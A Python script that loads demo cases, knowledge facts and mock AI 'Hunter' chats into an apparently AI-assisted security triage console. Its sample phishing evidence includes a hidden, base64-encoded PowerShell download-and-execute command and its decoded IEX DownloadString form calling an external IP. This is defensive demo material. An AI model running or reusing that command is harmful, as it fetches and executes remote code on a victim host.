#!/usr/bin/env python3
"""Load demo cases, Knowledge facts and Hunter conversations so the new pages can be tried without any accounts.

Usage (from the repository root, before or while SamiGPT runs):

    python scripts/load_demo_data.py --user <your console username>

Writes to the same folders SamiGPT uses (``data/cases``, ``data/knowledge.json``,
``data/hunter``, or ``SAMIGPT_DATA_DIR``). Refuses to run when cases already
exist unless you pass ``--force``. Remove the demo with ``--remove``.
The demo cases come from the sources
``splunk`` and ``defender`` with made-up hosts and users.
"""
import argparse
import json
import shutil
import sys
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from src.cases.store import CaseStore, _default_dir as cases_dir  # noqa: E402
from src.hunter.store import ConversationStore, _default_dir as hunter_dir  # noqa: E402
from src.knowledge.store import KnowledgeStore, _default_path as knowledge_path  # noqa: E402


def remove() -> None:
    for folder in (cases_dir(), hunter_dir()):
        if folder.is_dir():
            shutil.rmtree(folder)
    if knowledge_path().exists():
        knowledge_path().unlink()
    print("Removed cases, Hunter conversations and Knowledge.")


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--user", default=None, help="Console username that will own the Hunter conversations")
    parser.add_argument("--force", action="store_true", help="Add demo data even if cases already exist")
    parser.add_argument("--remove", action="store_true", help="Delete ALL cases, Hunter conversations and Knowledge")
    args = parser.parse_args()
    if args.remove:
        remove()
        return 0
    user = args.user
    if not user:
        try:
            from src.core.config_storage import get_section

            user = (get_section("web", {}) or {}).get("username")
        except Exception:
            user = None
    user = user or "admin"
    store = CaseStore()
    if store.list()["total"] and not args.force:
        print(f"{store.dir} already has cases. Use --force to add the demo anyway.")
        return 1
    kb = KnowledgeStore()
    hunter_store = ConversationStore()
    now = datetime.now(timezone.utc)


    def ago(**kw):
        return (now - timedelta(**kw)).isoformat()


    alerts = [
        ("spl-1", "splunk", "Encoded PowerShell spawned by Outlook", "high", 4,
         [("host", "FIN-WS-22"), ("user", "jdoe"), ("ip", "185.220.101.4"), ("process", "powershell.exe")], ago(minutes=42)),
        ("def-1", "defender", "Suspicious sign-in from an anonymous IP", "medium", 3,
         [("user", "a.rahman@contoso.com"), ("ip", "45.153.160.2")], ago(minutes=18)),
        ("spl-2", "splunk", "Brute force against VPN gateway", "high", 4, [("ip", "91.240.118.7"), ("host", "VPN-GW-01")], ago(minutes=9)),
        ("def-2", "defender", "Hidden file executed from Temp", "high", 4, [("host", "HR-LT-07"), ("hash", "8963a19fb992ad9a76")], ago(minutes=4)),
        ("spl-3", "splunk", "Scheduled task created by svc_backup", "low", 2, [("host", "SRV-BKP-02"), ("user", "svc_backup")], ago(hours=3)),
        ("def-3", "defender", "Mass download from SharePoint", "medium", 3, [("user", "k.ahmed@contoso.com")], ago(hours=5)),
        ("spl-4", "splunk", "Rare parent-child: w3wp.exe spawned cmd.exe", "critical", 5, [("host", "WEB-PRD-03"), ("process", "cmd.exe")], ago(minutes=2)),
    ]
    ids = {}
    for aid, src, title, sev, sid, ents, t in alerts:
        case, _ = store.create_from_alert({"id": aid, "title": title, "severity": sev, "severity_id": sid, "time": t,
                                           "description": f"{title}. Detected by the {src} correlation rule.",
                                           "rule": {"name": title, "id": f"rule-{aid}"},
                                           "mitre": [{"technique_id": "T1059.001", "tactic": "Execution"}] if "PowerShell" in title else [],
                                           "entities": [{"type": k, "value": v} for k, v in ents]}, source=src,
                                          connector_id=src)
        ids[aid] = case["id"]

    # 1: completed TP with full session and evidence, ServiceNow
    c = ids["spl-1"]
    store.set_status(c, "investigating")
    s = store.start_session(c)
    store.update_trace(c, s["id"], [
        {"kind": "think", "text": "Outlook spawning PowerShell with -enc is a classic phishing payload. Check the decoded command, then the network."},
        {"kind": "tool", "name": "memory_recall", "arguments": {"query": "FIN-WS sysmon index"}, "result": "FIN-WS-* are finance laptops; Sysmon is in index wineventlog", "phase": "done"},
        {"kind": "tool", "name": "siem_run_query", "arguments": {"dialect": "spl", "query": "index=wineventlog host=FIN-WS-22 EventCode=1 Image=*powershell.exe | table _time CommandLine ParentImage"}, "result": "3 events: powershell -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4ARABvAHcAbgBsAG8AYQBkAFMAdAByAGkAbgBnACgAJwBoAHQAdABwADoALwAvADEAOAA1AC4AMgAyADAALgAxADAAMQAuADQALwBhACcAKQA=", "phase": "done"},
        {"kind": "tool", "name": "siem_run_query", "arguments": {"dialect": "spl", "query": "index=firewall src=FIN-WS-22 dest=185.220.101.4"}, "result": "14 connections, 2.1 MB out, 08:12–08:19", "phase": "done"},
        {"kind": "tool", "name": "case_submit_verdict", "arguments": {"verdict": "true_positive", "confidence": 0.94}, "result": "ok", "phase": "done"},
    ])
    store.add_evidence(c, kind="process", title="powershell.exe -nop -w hidden -enc … (IEX DownloadString)", value="Decoded: IEX (New-Object Net.WebClient).DownloadString('http://185.220.101.4/a')", source="Splunk", session_id=s["id"], verdict_relevance="supports")
    store.add_evidence(c, kind="ip", title="185.220.101.4 is a Tor exit node", value="Listed on 6 threat feeds; first seen 2024", source="Threat intel", session_id=s["id"], verdict_relevance="supports")
    store.add_evidence(c, kind="email", title="Invoice_8812.docm from billing@supp1ier-invoices.com", value="Delivered 08:09; macro-enabled attachment opened 08:11", source="Defender for Office 365", session_id=s["id"], verdict_relevance="supports")
    store.add_evidence(c, kind="user", title="jdoe has no admin rights", source="Entra ID", session_id=s["id"], verdict_relevance="context")
    store.submit_verdict(c, verdict="true_positive", confidence=0.94, session_id=s["id"],
                         summary="A macro in a phishing attachment launched hidden, encoded PowerShell that downloaded a second stage from a Tor exit node. 2.1 MB left the host in seven minutes. This is a real compromise of FIN-WS-22.",
                         reasons=["Outlook → Word → PowerShell chain with -enc and -w hidden", "Download from 185.220.101.4 (Tor exit node)", "Sender domain registered 3 days ago"],
                         recommended_actions=["Isolate FIN-WS-22 in Defender", "Reset jdoe's password and revoke sessions", "Block supp1ier-invoices.com at the mail gateway", "Search for the same attachment hash in other mailboxes"])
    store.finish_session(c, s["id"], status="completed", usage={"total_tokens": 18420, "cost_usd": 0.0412}, model="claude-sonnet-5-5",
                         summary="Phishing macro → encoded PowerShell → Tor download. True positive.")
    store.set_status(c, "completed", detail="Verdict ready for review")
    store.set_external(c, "servicenow", {"number": "SIR0010412", "sys_id": "a" * 32, "table": "sn_si_incident", "url": "https://acme.service-now.com/nav_to.do?uri=sn_si_incident.do%3Fsys_id%3Daaaa"})
    store.add_note(c, "Called jdoe: did open the invoice. Laptop handed to IT.", author=user)

    # 2: waiting on analyst
    c = ids["def-1"]
    store.set_status(c, "investigating")
    s = store.start_session(c)
    store.add_evidence(c, kind="signin", title="Sign-in from 45.153.160.2 (NL, anonymous proxy)", source="Defender", session_id=s["id"], verdict_relevance="supports")
    store.add_evidence(c, kind="signin", title="MFA satisfied by Authenticator push", source="Entra ID", session_id=s["id"], verdict_relevance="refutes")
    store.ask_analyst(c, question="Is a.rahman travelling or using a personal VPN this week?", options=["Yes, travelling", "No", "I'll check"], session_id=s["id"])
    store.finish_session(c, s["id"], status="waiting", usage={"total_tokens": 6100}, summary="Sign-in passed MFA from an anonymizer. Need to know if the user is travelling.")
    store.set_status(c, "waiting_on_analyst", detail="Is a.rahman travelling or using a personal VPN this week?")

    # 3: investigating
    c = ids["spl-2"]
    store.set_status(c, "investigating")
    s = store.start_session(c)
    store.update_trace(c, s["id"], [{"kind": "tool", "name": "siem_run_query", "arguments": {"dialect": "spl", "query": "index=vpn_logs src=91.240.118.7 | stats count by user action"}, "phase": "running"}])

    # 4: investigating
    c = ids["def-2"]
    store.set_status(c, "investigating")
    s = store.start_session(c)
    store.update_trace(c, s["id"], [{"kind": "tool", "name": "siem_run_query", "arguments": {"dialect": "kql", "query": "DeviceProcessEvents | where DeviceName == 'HR-LT-07'"}, "phase": "running"}])

    # 5: completed FP, analyst confirmed
    c = ids["spl-3"]
    store.set_status(c, "investigating")
    s = store.start_session(c)
    store.submit_verdict(c, verdict="false_positive", confidence=0.97, session_id=s["id"], summary="svc_backup creates this task every night at 02:00 as part of Veeam jobs (known fact K-3).", reasons=["Matches approved knowledge about svc_backup"], recommended_actions=["Tune the rule to exclude svc_backup on SRV-BKP-*"])
    store.finish_session(c, s["id"], status="completed", usage={"total_tokens": 2300})
    store.set_status(c, "completed")
    store.analyst_verdict(c, verdict="false_positive", actor=user, comment="Known backup job.")

    # 6: error
    c = ids["def-3"]
    store.set_status(c, "investigating")
    for i in range(3):
        s = store.start_session(c)
        store.finish_session(c, s["id"], status="failed", error="Microsoft Graph HTTP 429 on POST /v1.0/security/runHuntingQuery: TooManyRequests")
        if i < 2:
            store.set_status(c, "queued")
            store.set_status(c, "investigating")
    store.set_status(c, "error", error="Microsoft Graph HTTP 429: TooManyRequests (after 3 attempts)", detail="Failed after 3 attempts")
    # 7 stays queued

    for about, fact, by_agent, uses in [
        ("splunk", "Sysmon process events are in index wineventlog (EventCode=1)", False, 41),
        ("assets", "FIN-WS-* hosts are finance laptops; HR-LT-* are HR laptops", False, 23),
        ("identity", "svc_backup runs scheduled PowerShell on SRV-BKP-* every night at 02:00 (Veeam)", False, 12),
        ("network", "185.220.0.0/16 traffic is never business traffic here", False, 7),
        ("defender", "Defender device groups: FIN, HR, SRV, WEB match host prefixes", False, 9),
        ("splunk", "VPN authentication logs are in index vpn_logs, field user is the UPN", True, 0),
        ("identity", "a.rahman is in the Dubai sales team and travels often", True, 0),
    ]:
        f = kb.add(about=about, fact=fact, actor="agent" if by_agent else user, by_agent=by_agent, case_id=ids["spl-1"] if by_agent else None)
        if uses:
            facts = kb._load()
            for x in facts:
                if x["id"] == f["id"]:
                    x["uses"] = uses
                    x["last_used_at"] = ago(minutes=uses)
            kb._save(facts)

    conv = hunter_store.create(owner=user, title="Encoded PowerShell across finance")
    hunter_store.append(conv["id"], role="analyst", text="Did any other FIN-WS host run encoded PowerShell in the last 24 hours?", author=user)
    hunter_store.append(conv["id"], role="hunter", author="Hunter", text="Yes, one more: FIN-WS-31 ran the same command at 08:26, launched by WINWORD.EXE from the same Invoice_8812.docm.\n\nIt also connected to 185.220.101.4 (6 connections, 340 KB out). No other FIN-WS hosts match.\n\nI'd open a case for FIN-WS-31 and check whether its user received the same email.",
                        tokens=5230, trace=[{"name": "siem_run_query", "args": '{"dialect": "spl", "query": "index=wineventlog host=FIN-WS-* EventCode=1 CommandLine=\\"*-enc*\\" earliest=-24h | stats count by host ParentImage"}', "result": "FIN-WS-22 (3), FIN-WS-31 (1)", "status": "done"}])
    hunter_store.append(conv["id"], role="analyst", text="Who received the email?", author=user)
    hunter_store.append(conv["id"], role="hunter", author="Hunter", text="Three mailboxes received Invoice_8812.docm from billing@supp1ier-invoices.com: jdoe, s.khalil and m.osman. Only jdoe and s.khalil (FIN-WS-31) opened it.", tokens=3110,
                        trace=[{"name": "siem_run_query", "args": '{"dialect": "kql", "query": "EmailAttachmentInfo | where FileName == \\"Invoice_8812.docm\\" | project RecipientEmailAddress"}', "result": "3 rows", "status": "done"}])
    c2 = hunter_store.create(owner=user, title="Shift handover summary", case_id=None)
    hunter_store.append(c2["id"], role="analyst", text="Summarize yesterday's true positives for the handover", author=user)
    hunter_store.append(c2["id"], role="hunter", author="Hunter", text="Two true positives yesterday: CASE-0001 (phishing to PowerShell on FIN-WS-22) and a password spray on VPN that was blocked.", tokens=2100)
    import json  # noqa: E402
    p = hunter_store.dir / f"{c2['id']}.json"
    d = json.loads(p.read_text())
    for m in d["messages"]:
        m["at"] = ago(days=1, hours=2)
    d["updated_at"] = d["created_at"] = ago(days=1, hours=2)
    p.write_text(json.dumps(d))


    print(f"Demo loaded: {len(ids)} cases in {store.dir}, Knowledge in {kb.path}, Hunter chats for {user!r} in {hunter_store.dir}.")
    print("Open SamiGPT and go to Investigations -> Command Center.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
